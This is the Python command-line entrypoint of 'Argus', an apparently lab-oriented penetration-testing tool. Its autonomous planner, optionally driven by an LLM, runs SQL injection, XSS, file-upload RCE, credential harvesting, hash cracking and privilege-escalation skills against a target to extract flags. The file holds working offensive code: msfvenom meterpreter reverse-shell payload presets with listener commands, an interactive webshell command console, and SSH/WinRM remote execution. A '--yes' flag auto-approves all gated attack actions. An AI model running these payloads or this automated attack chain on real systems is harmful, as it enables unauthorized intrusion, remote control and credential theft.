#!/usr/bin/env python3
"""
Argus CLI entrypoint (Brain + optional GUI actions).
"""
from __future__ import annotations

import argparse
import os
import re
import subprocess
import sys
from pathlib import Path

from argus import payloads as payload_lib
from argus.brain import Brain
from argus.browser import BrowserSession
from argus.desktop_browser import DesktopBrowser
from argus.evidence import EvidenceStore
from argus.gui_agent import GuiAgent
from argus.http_client import HttpSession
from argus.llm import LLMClient
from argus.memory import Memory
from argus.planner import Context, Planner
from argus.protocol import Result
from argus.recovery import RecoveryEngine
from argus.registry import Tool, ToolRegistry
from argus.ssh_client import SshSession
from argus.safety import requires_approval as _requires_approval
from argus.skills.advisor import LLMAdvisorSkill
from argus.skills.ad import AdEnumSkill
from argus.skills.auth import AuthProbeSkill, JwtSkill
from argus.skills.blue import BlueTeamSkill
from argus.skills.cloud import CloudEnumSkill
from argus.skills.creds import CredsHarvestSkill, HashCrackSkill
from argus.skills.dvwa import DvwaSkill
from argus.skills.privesc import PrivescSkill
from argus.skills.recon import ReconSkill, WebDetectSkill
from argus.skills.report import build_report
from argus.skills.ssh_privesc import PrivescProofSkill, SshPrivescSkill
from argus.skills.upload import UploadRceSkill
from argus.skills.web_enum import DirEnumSkill, SqliSkill
from argus.skills.windows import WindowsPrivescSkill
from argus.skills.web_probes import (
    IdorSkill,
    LfiSkill,
    NucleiSkill,
    SsrfSkill,
    SstiSkill,
    SurfaceSkill,
    XssSkill,
)


def print_result(res):
    print(f"[{res.status.upper()}] {res.summary}")
    if res.evidence_files:
        for f in res.evidence_files:
            print(f"  evidence: {f}")
    if res.data:
        for k, v in res.data.items():
            if k == "log_file":
                continue
            text = str(v)
            if len(text) > 800:
                text = f"{text[:800]}... ({len(str(v))} chars)"
            print(f"  {k}: {text}")


def confirm_approval(action: str, target: str) -> bool:
    try:
        ans = input(f"APPROVE: {action} against {target}? (y/n): ").strip().lower()
    except EOFError:
        return False
    return ans == "y"


def cmd_status(store: EvidenceStore):
    import shutil

    print("Argus status")
    print(f"- evidence dir: {store.base_dir}")
    print(f"- python: {sys.version.split()[0]}")
    print(f"- nmap: {'yes' if shutil.which('nmap') else 'no'}")
    print(f"- ffuf: {'yes' if shutil.which('ffuf') else 'no'}")
    print(f"- curl: {'yes' if shutil.which('curl') else 'no'}")
    print(f"- ping: {'yes' if shutil.which('ping') else 'no'}")
    print(f"- sqlmap: {'yes' if shutil.which('sqlmap') else 'no'}")
    shot = next((t for t in ("scrot", "gnome-screenshot", "import") if shutil.which(t)), None)
    print(f"- screenshot tool: {shot or 'no'}")
    chrome = next((t for t in ("chromium", "chromium-browser", "google-chrome") if shutil.which(t)), None)
    print(f"- browser: {chrome or 'no'}")
    print(f"- DISPLAY: {os.environ.get('DISPLAY') or '<unset>'}")
    try:
        import playwright  # noqa: F401
        print("- playwright: yes")
    except Exception:
        print("- playwright: no")


PAYLOAD_PRESETS = {
    "android": ("android/meterpreter/reverse_tcp", "raw", "payload_android.apk"),
    "windows": ("windows/x64/meterpreter/reverse_tcp", "exe", "payload_windows.exe"),
    "linux": ("linux/x64/meterpreter/reverse_tcp", "elf", "payload_linux.elf"),
    "macos": ("osx/x64/meterpreter_reverse_tcp", "macho", "payload_macos.macho"),
}


def cmd_webshell(url: str) -> int:
    """Interactive command console through an uploaded webshell."""
    import requests

    s = requests.Session()
    print(f"[*] Argus shell -> {url}")
    print("[*] Type commands; 'exit' quits.")
    while True:
        try:
            line = input("argus-shell> ")
        except EOFError:
            break
        if not line.strip() or line.strip() in ("exit", "quit"):
            break
        try:
            r = s.get(url, params={"c": line}, timeout=90)
            print(r.text.rstrip())
        except Exception as e:
            print(f"[error] {e}")
    return 0


def cmd_payload(platform: str, lhost: str, lport: int, yes: bool = False) -> int:
    store = EvidenceStore(Path(__file__).resolve().parent / "evidence")
    out_dir = store.base_dir / "payloads"
    out_dir.mkdir(parents=True, exist_ok=True)

    if platform in payload_lib.TEMPLATES:
        template, filename = payload_lib.TEMPLATES[platform]
        content = payload_lib.render(template, lhost, lport)
        out = out_dir / filename
        print(f"[*] Payload : {platform}")
        print(f"[*] LHOST   : {lhost}  LPORT: {lport}")
        print(f"[*] Output  : {out}")
        print("[!] Authorized labs only.")
        if not yes:
            try:
                ans = input("Generate this payload? (y/n): ").strip().lower()
            except EOFError:
                ans = "n"
            if ans != "y":
                print("Cancelled.")
                return 2
        out.write_text(content, encoding="utf-8")
        store.add_finding(f"Payload built ({platform})", f"{out}\nLHOST={lhost} LPORT={lport}")
        print(f"[SUCCESS] {out} ({out.stat().st_size} bytes)")
        if platform.startswith("reverse_"):
            print(f"[*] Start a listener:  nc -lvnp {lport}")
        return 0

    payload, fmt, filename = PAYLOAD_PRESETS[platform]
    out = out_dir / filename

    print(f"[*] Payload : {payload}")
    print(f"[*] LHOST   : {lhost}  LPORT: {lport}")
    print(f"[*] Output  : {out}  (format {fmt})")
    print("[!] Authorized labs only.")
    if not yes:
        try:
            ans = input("Generate this payload? (y/n): ").strip().lower()
        except EOFError:
            ans = "n"
        if ans != "y":
            print("Cancelled.")
            return 2

    cmd = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}", "-f", fmt, "-o", str(out)]
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
    log = store.save_log(f"payload_{platform}", (proc.stdout or "") + (proc.stderr or ""))
    if proc.returncode != 0 or not out.exists():
        print(f"[FAILED] msfvenom exit={proc.returncode}; see {log}")
        return 1
    handler = (
        f"msfconsole -q -x \"use exploit/multi/handler; set payload {payload}; "
        f"set LHOST {lhost}; set LPORT {lport}; run\""
    )
    print(f"[SUCCESS] {out} ({out.stat().st_size} bytes)")
    print(f"[*] Start the listener with:\n    {handler}")
    store.add_finding(f"Payload built ({platform})", f"{payload} LHOST={lhost} LPORT={lport}\n{out}")
    return 0


def build_registry(store: EvidenceStore, approved: bool):
    """Wire every capability into one registry the planner dispatches through."""
    brain = Brain(store, approved=approved)
    browser = BrowserSession(store, approved=approved)
    desktop = DesktopBrowser(store, approved=approved)
    http = HttpSession(store, approved=approved)
    registry = ToolRegistry(approved=approved)

    def reg(name, category, description, handler, needs_target=True):
        registry.register(
            Tool(
                name=name,
                category=category,
                description=description,
                handler=handler,
                requires_approval=_requires_approval(name),
                needs_target=needs_target,
            )
        )

    # CLI tools
    reg("ping", "cli", "Ping a host.", lambda target, params: brain.ping(target))
    reg("nmap", "cli", "Nmap service scan (top 100 ports).", lambda target, params: brain.nmap(target))
    reg("curl", "cli", "Fetch a URL.", lambda target, params: brain.curl_url(params.get("url", target)))
    reg(
        "ffuf",
        "cli",
        "Fuzz a URL path.",
        lambda target, params: brain.ffuf(
            params.get("url", target),
            params.get("wordlist", "/usr/share/wordlists/dirb/common.txt"),
        ),
    )
    reg("sqlmap", "cli", "SQL injection scan (approval).", lambda target, params: brain.sqlmap(params.get("url", target)))
    reg(
        "nuclei",
        "cli",
        "Nuclei template scan.",
        lambda target, params: brain.run_command(
            ["nuclei", "-u", params.get("url", target), "-silent", "-severity", "low,medium,high,critical"],
            "nuclei",
            target,
            {"url": params.get("url", target)},
        ),
    )

    # Browser hands (Selenium, HTTP fallback)
    reg("browser_open", "browser", "Open a URL in the browser.", lambda target, params: browser.goto(params.get("url", target)))
    reg("browser_text", "browser", "Read the current page text.", lambda target, params: browser.text(params.get("url")))
    reg("browser_links", "browser", "List links and forms on the page.", lambda target, params: browser.links())
    reg("browser_screenshot", "browser", "Screenshot the page.", lambda target, params: browser.screenshot(params.get("label", "page")))
    reg("browser_click", "browser", "Click an element (approval).", lambda target, params: browser.click(params["selector"], approved=approved))
    reg("browser_type", "browser", "Fill a field (approval).", lambda target, params: browser.fill(params["selector"], params["value"], approved=approved))
    reg("browser_submit", "browser", "Submit a form (approval).", lambda target, params: browser.submit(params.get("selector", "form"), approved=approved))
    reg("browser_cookies", "browser", "Read browser cookies.", lambda target, params: browser.cookies())
    reg(
        "browser_cookie_set",
        "browser",
        "Set a browser cookie.",
        lambda target, params: browser.set_cookie(params["name"], params["value"], params.get("domain", ""), approved=approved),
    )
    reg("browser_evaluate", "browser", "Run JavaScript in the page (approval).", lambda target, params: browser.evaluate(params["js"], approved=approved))

    # HTTP hands (cookie-preserving requests session)
    reg("http_get", "browser", "HTTP GET with session cookies.", lambda target, params: http.get(params.get("url", target)))
    reg(
        "http_post",
        "browser",
        "HTTP POST with session cookies (approval).",
        lambda target, params: http.post(params.get("url", target), params.get("data", {}), approved=approved),
    )
    reg(
        "http_cookie_set",
        "browser",
        "Set a session cookie.",
        lambda target, params: http.set_cookie(params["name"], params["value"], params.get("domain", "")),
        needs_target=False,
    )
    reg("http_cookies", "browser", "List session cookies.", lambda target, params: http.cookies(), needs_target=False)
    reg(
        "http_upload",
        "browser",
        "Multipart file upload (approval).",
        lambda target, params: http.upload(
            params.get("url", target),
            params["field"],
            params["filename"],
            params["content"],
            params.get("content_type", "application/octet-stream"),
        ),
    )
    reg(
        "smb_enum",
        "cli",
        "SMB/AD enumeration with enum4linux.",
        lambda target, params: brain.run_command(["timeout", "100", "enum4linux", "-a", target], "smb_enum", target),
    )

    # Desktop GUI hands: real Chromium window driven by xdotool
    reg("desktop_browser_open", "gui", "Open a Chromium window on the desktop.", lambda target, params: desktop.open(params.get("url", target)))
    reg("desktop_type", "gui", "Type text into the focused browser window (approval).", lambda target, params: desktop.type_text(params["text"], approved=approved))
    reg("desktop_key", "gui", "Press keys in the browser window (approval).", lambda target, params: desktop.key(params["keys"], approved=approved))
    reg("desktop_click", "gui", "Click at desktop coordinates (approval).", lambda target, params: desktop.click(params["x"], params["y"], approved=approved))
    reg("desktop_screenshot", "gui", "Screenshot the desktop.", lambda target, params: desktop.screenshot(params.get("label", "gui")), needs_target=False)
    reg("desktop_window_title", "gui", "Read the browser window title.", lambda target, params: desktop.window_title(), needs_target=False)
    reg(
        "desktop_open_app",
        "gui",
        "Launch a desktop app: chromium, burpsuite, wireshark, zenmap, terminal, files, flameshot (approval).",
        lambda target, params: desktop.open_app(params["app"], approved=approved),
        needs_target=False,
    )
    reg("desktop_flameshot", "gui", "Capture the screen with Flameshot.", lambda target, params: desktop.flameshot(params.get("label", "flameshot")), needs_target=False)
    reg("desktop_list_windows", "gui", "List visible desktop windows.", lambda target, params: desktop.list_windows(), needs_target=False)
    reg("desktop_focus_window", "gui", "Focus a window by title.", lambda target, params: desktop.focus_window(params["name"]), needs_target=False)

    # Self-upgrade: install a missing tool (approved runs only)
    def install_tool(target, params):
        import re as _re
        import subprocess as _sp

        pkg = params.get("package", "")
        if not _re.fullmatch(r"[a-z0-9][a-z0-9+.-]{1,40}", pkg):
            return Result(task_id="", status="failed", summary=f"refusing package name: {pkg}")
        proc = _sp.run(["sudo", "apt-get", "install", "-y", pkg], capture_output=True, text=True, timeout=300)
        log = store.save_log(f"install_{pkg}", (proc.stdout or "") + (proc.stderr or ""))
        return Result(
            task_id="",
            status="success" if proc.returncode == 0 else "failed",
            summary=f"apt install {pkg} exit={proc.returncode}",
            data={"log_file": str(log)},
            evidence_files=[str(log)],
        )

    reg("install_tool", "cli", "Install a missing tool with apt (approval).", install_tool, needs_target=False)

    def hash_crack(target, params):
        hashes = params.get("hashes", [])
        wordlist = params.get("wordlist", "/usr/share/wordlists/rockyou.txt")

        def fmt(h):
            h = h.strip()
            if h.startswith("$6$"): return "sha512crypt"
            if h.startswith("$5$"): return "sha256crypt"
            if h.startswith("$1$"): return "md5crypt"
            if h.startswith("$2"): return "bcrypt"
            if re.fullmatch(r"[a-f0-9]{32}", h, re.I): return "raw-md5"
            if re.fullmatch(r"[a-f0-9]{40}", h, re.I): return "raw-sha1"
            if re.fullmatch(r"[a-f0-9]{64}", h, re.I): return "raw-sha256"
            return None

        groups = {}
        for h in hashes:
            f = fmt(h)
            if f:
                groups.setdefault(f, []).append(h.strip())
        cracked, logs = {}, []
        for f, hs in groups.items():
            hfile = store.base_dir / "tasks" / f"hashes_{f}.txt"
            hfile.parent.mkdir(parents=True, exist_ok=True)
            hfile.write_text("\n".join(hs) + "\n")
            proc = subprocess.run(["john", f"--format={f}", f"--wordlist={wordlist}", str(hfile)], capture_output=True, text=True, timeout=900)
            # Map each hash individually: for bare hashes john --show prints "?:password".
            for h in hs:
                one = store.base_dir / "tasks" / f"one_{h[:10]}.txt"
                one.write_text(h + "\n")
                show = subprocess.run(["john", f"--format={f}", "--show", str(one)], capture_output=True, text=True, timeout=60)
                for line in show.stdout.splitlines():
                    if ":" in line and not line.startswith("0 "):
                        pw = line.split(":")[1].strip()
                        if pw:
                            cracked[h] = pw
                        break
            logs.append(store.save_log(f"hash_crack_{f}", (proc.stdout or "") + (proc.stderr or "")))
        log = logs[0] if logs else store.save_log("hash_crack", "no supported hashes")
        return Result(
            task_id="",
            status="success" if cracked else "failed",
            summary=f"cracked {len(cracked)}/{len(hashes)} hashes",
            data={"cracked": cracked, "log_file": str(log)},
            evidence_files=[str(p) for p in logs],
        )

    reg("hash_crack", "cli", "Crack hashes with John (rockyou).", hash_crack, needs_target=False)
    return registry, browser, desktop


def cmd_agent(target: str, max_steps: int = 40, yes: bool = False,
              llm_url: str | None = None, llm_model: str | None = None, llm_key: str | None = None,
              nuclei: bool = False, ssh_creds: str | None = None,
              win_creds: str | None = None, win_domain: str | None = None) -> int:
    store = EvidenceStore(Path(__file__).resolve().parent / "evidence")
    memory = Memory(store.base_dir / "memory.db")
    registry, browser, desktop = build_registry(store, approved=yes)

    # Validated-engagement memory: surface earlier solves for this target/goal.
    prior = memory.solve_search(target)
    if prior:
        print(f"[*] {len(prior)} prior solve(s) in memory for {target}:")
        for solve in prior[:3]:
            print(f"    - {solve['summary'][:160]}")

    ctx = Context(
        goal=f"Pentest {target}, map the app, extract flags",
        target=target,
        memory=memory,
        store=store,
        registry=registry,
        approved=yes,
    )
    skills = [
        ReconSkill(),
        WebDetectSkill(),
        DirEnumSkill(),
        SurfaceSkill(),
        DvwaSkill(),
        SqliSkill(),
        XssSkill(),
        LfiSkill(),
        IdorSkill(),
        SsrfSkill(),
        SstiSkill(),
        CredsHarvestSkill(),
        HashCrackSkill(),
        UploadRceSkill(),
        AuthProbeSkill(),
        JwtSkill(),
        PrivescSkill(),
        AdEnumSkill(),
    ]
    if nuclei:
        skills.insert(4, NucleiSkill())
    if ssh_creds and ":" in ssh_creds:
        user, passwd = ssh_creds.split(":", 1)
        ssh = SshSession(store, target, user, passwd)
        registry.register(
            Tool(
                name="ssh_exec",
                category="cli",
                description="Run a command over SSH.",
                handler=lambda target, params: ssh.exec(params["cmd"]),
            )
        )
        ctx.set_fact("ssh_target", f"{user}@{target}")
        skills.append(SshPrivescSkill())
        skills.append(PrivescProofSkill())
        skills.append(BlueTeamSkill())
        skills.append(CloudEnumSkill())
        print(f"[*] SSH enumeration enabled for {user}@{target}")
    if win_creds and ":" in win_creds:
        wuser, wpass = win_creds.split(":", 1)
        wdomain = win_domain or ""

        def win_exec(target, params):
            cmd = ["nxc", "winrm", target, "-u", wuser, "-p", wpass]
            if wdomain:
                cmd += ["-d", wdomain]
            cmd += ["-x", params["cmd"]]
            return brain.run_command(cmd, "win_exec", target, {"cmd": params["cmd"]})

        registry.register(
            Tool(name="win_exec", category="cli", description="Run a command over WinRM.", handler=win_exec)
        )
        ctx.set_fact("win_target", f"{wdomain + '/' if wdomain else ''}{wuser}@{target}")
        skills.append(WindowsPrivescSkill())
        print(f"[*] Windows enumeration enabled for {ctx.fact('win_target')}")
    llm = LLMClient(base_url=llm_url, model=llm_model, api_key=llm_key)
    if llm.available():
        print(f"[*] LLM brain enabled: {llm.model} @ {llm.base_url}")
        skills.append(LLMAdvisorSkill(llm))

    def on_step(skill, proposal, result):
        print(f"[{skill.name}] {proposal['tool']} -> [{result.status.upper()}] {result.summary[:160]}")

    planner = Planner(ctx, skills, max_steps=max_steps, on_step=on_step, recovery=RecoveryEngine(memory, registry.names()))
    outcome = planner.run()
    browser.close()
    desktop.close()
    report = build_report(ctx)
    print()
    print(f"[*] Run {outcome['run_id']}: {outcome['status']} after {outcome['steps']} steps")
    print(f"[*] Task tree: {outcome.get('task_tree')}")
    val = outcome.get("validation", {})
    if val.get("validated"):
        print(f"[*] Validated findings: {val['validated']}")
    if ctx.recoveries:
        print(f"[*] Self-healing: {len(ctx.recoveries)} recovery action(s)")
        for rec in ctx.recoveries[:5]:
            print(f"    - {rec['tool']}: {rec['reason']} -> {rec['remedy']} (retry {rec['retry_status']})")
    if ctx.fact("flag"):
        print(f"[*] FLAG: {ctx.fact('flag')}")
    elif ctx.fact("flags"):
        print(f"[*] FLAGS: {ctx.fact('flags')}")
    print(f"[*] Report: {report}")
    memory.close()
    return 0


def cmd_memory() -> int:
    store = EvidenceStore(Path(__file__).resolve().parent / "evidence")
    memory = Memory(store.base_dir / "memory.db")
    runs = memory.recent_runs()
    print("Recent runs:")
    if not runs:
        print("  (none)")
    for r in runs:
        print(f"  - {r['run_id']} [{r['status']}] {r['target']} :: {r['goal']}")
    print("\nRecent facts:")
    for f in memory.all_facts(limit=40):
        print(f"  - [{f['target']}] {f['key']} = {f['value'][:120]}")
    memory.close()
    return 0


def main():
    parser = argparse.ArgumentParser(prog="argus", description="Argus pentest automation (Kali MVP)")
    sub = parser.add_subparsers(dest="cmd", required=True)

    sub.add_parser("status")

    p_ping = sub.add_parser("ping")
    p_ping.add_argument("target")

    p_nmap = sub.add_parser("nmap")
    p_nmap.add_argument("target")

    p_curl = sub.add_parser("curl")
    p_curl.add_argument("url")

    p_ffuf = sub.add_parser("ffuf")
    p_ffuf.add_argument("url")
    p_ffuf.add_argument("--wordlist", default="/usr/share/wordlists/dirb/common.txt")

    p_sqlmap = sub.add_parser("sqlmap")
    p_sqlmap.add_argument("url")
    p_sqlmap.add_argument("--approve", action="store_true", help="Confirm approval for this run")

    p_ss = sub.add_parser("screenshot")
    p_ss.add_argument("--label", default="desktop")

    p_browser = sub.add_parser("browser")
    p_browser.add_argument("url")
    p_browser.add_argument("--label", default="")

    p_ocr = sub.add_parser("ocr")
    p_ocr.add_argument("image")

    p_click = sub.add_parser("click")
    p_click.add_argument("x", type=int)
    p_click.add_argument("y", type=int)
    p_click.add_argument("--approve", action="store_true", help="Confirm approval for this action")

    p_type = sub.add_parser("type")
    p_type.add_argument("text")
    p_type.add_argument("--approve", action="store_true", help="Confirm approval for this action")

    p_report = sub.add_parser("report")
    p_report.add_argument("target", nargs="?", default="")

    p_demo = sub.add_parser("demo")
    p_demo.add_argument("target")

    p_agent = sub.add_parser("agent", help="Autonomous planner/executor run against a target")
    p_agent.add_argument("target")
    p_agent.add_argument("--max-steps", type=int, default=60)
    p_agent.add_argument("--yes", action="store_true", help="Auto-approve gated actions (authorized labs only)")
    p_agent.add_argument("--llm-url", default=None, help="OpenAI-compatible base URL (e.g. http://localhost:11434/v1)")
    p_agent.add_argument("--llm-model", default=None, help="Model name for the LLM brain")
    p_agent.add_argument("--llm-key", default=None, help="API key for the LLM endpoint (optional)")
    p_agent.add_argument("--nuclei", action="store_true", help="Also run Nuclei template scan (slower)")
    p_agent.add_argument("--ssh-creds", default=None, help="user:password for SSH enumeration (e.g. user:password)")
    p_agent.add_argument("--win-creds", default=None, help="user:password for Windows/WinRM enumeration")
    p_agent.add_argument("--win-domain", default=None, help="Windows domain for --win-creds")

    p_payload = sub.add_parser("payload", help="Build a reverse-shell payload with msfvenom (authorized labs only)")
    p_payload.add_argument("--platform", choices=list(PAYLOAD_PRESETS) + list(payload_lib.TEMPLATES), required=True)
    p_payload.add_argument("--lhost", required=True, help="Your listener IP")
    p_payload.add_argument("--lport", type=int, default=4444)
    p_payload.add_argument("--yes", action="store_true", help="Skip the approval prompt")

    p_ws = sub.add_parser("webshell", help="Interactive command console through an uploaded webshell")
    p_ws.add_argument("url", help="Webshell URL, e.g. http://10.0.0.5/uploads/shell.php")

    sub.add_parser("memory", help="Show recent runs and facts")

    sub.add_parser("lessons", help="Show self-healing lessons learned from failures")

    sub.add_parser("hud", help="Launch the always-on-top desktop HUD (tkinter)")

    args = parser.parse_args()

    store = EvidenceStore(Path(__file__).resolve().parent / "evidence")
    gui = GuiAgent(store)

    if args.cmd == "status":
        cmd_status(store)
        return 0

    if args.cmd == "agent":
        return cmd_agent(args.target, args.max_steps, args.yes, args.llm_url, args.llm_model, args.llm_key, args.nuclei, args.ssh_creds, args.win_creds, args.win_domain)

    if args.cmd == "memory":
        return cmd_memory()

    if args.cmd == "lessons":
        store = EvidenceStore(Path(__file__).resolve().parent / "evidence")
        memory = Memory(store.base_dir / "memory.db")
        rows = memory.lessons()
        print("Self-healing lessons:")
        if not rows:
            print("  (none yet)")
        for row in rows:
            print(f"  - [{row['tool']}] {row['reason']}: {row['remedy']} (attempts={row['attempts']}, successes={row['successes']})")
        memory.close()
        return 0

    if args.cmd == "hud":
        from argus.hud import run_hud

        return run_hud()

    if args.cmd == "payload":
        return cmd_payload(args.platform, args.lhost, args.lport, args.yes)

    if args.cmd == "webshell":
        return cmd_webshell(args.url)

    approved = getattr(args, "approve", False)

    if args.cmd == "ping":
        brain = Brain(store, approved=False)
        res = brain.ping(args.target)
        print_result(res)
        store.add_finding(f"Ping {args.target}", res.summary)
        return 0 if res.status == "success" else 1

    if args.cmd == "nmap":
        brain = Brain(store, approved=False)
        res = brain.nmap(args.target)
        print_result(res)
        store.add_finding(f"Nmap {args.target}", res.summary)
        return 0 if res.status == "success" else 1

    if args.cmd == "curl":
        brain = Brain(store, approved=False)
        res = brain.curl_url(args.url)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "ffuf":
        brain = Brain(store, approved=False)
        res = brain.ffuf(args.url, args.wordlist)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "sqlmap":
        if not approved:
            approved = confirm_approval("sqlmap", args.url)
        brain = Brain(store, approved=approved)
        res = brain.sqlmap(args.url)
        print_result(res)
        if res.status == "needs_approval":
            return 2
        store.add_finding(f"SQLMap {args.url}", res.summary)
        return 0 if res.status == "success" else 1

    if args.cmd == "screenshot":
        res = gui.screenshot(args.label)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "browser":
        res = gui.browser_screenshot(args.url, args.label or None)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "ocr":
        res = gui.ocr(args.image)
        print_result(res)
        return 0 if res.status == "success" else 1

    if args.cmd == "click":
        ok = approved or confirm_approval("click", f"({args.x}, {args.y})")
        res = gui.click(args.x, args.y, approved=ok)
        print_result(res)
        if res.status == "needs_approval":
            return 2
        return 0 if res.status == "success" else 1

    if args.cmd == "type":
        ok = approved or confirm_approval("type", "focused window")
        res = gui.type_text(args.text, approved=ok)
        print_result(res)
        if res.status == "needs_approval":
            return 2
        return 0 if res.status == "success" else 1

    if args.cmd == "report":
        from skills.report_skill import run as run_report

        print(run_report(args.target)["summary"])
        return 0

    if args.cmd == "demo":
        brain = Brain(store, approved=False)
        print("[*] Demo: ping + nmap + screenshot")
        r1 = brain.ping(args.target)
        print_result(r1)
        r2 = brain.nmap(args.target)
        print_result(r2)
        r3 = gui.screenshot("demo")
        print_result(r3)
        store.add_finding("Demo run", f"Target: {args.target}\nPing: {r1.status}\nNmap: {r2.status}\nScreenshot: {r3.status}")
        print(f"[*] Findings saved to: {store.findings_path}")
        return 0

    return 0


if __name__ == "__main__":
    raise SystemExit(main())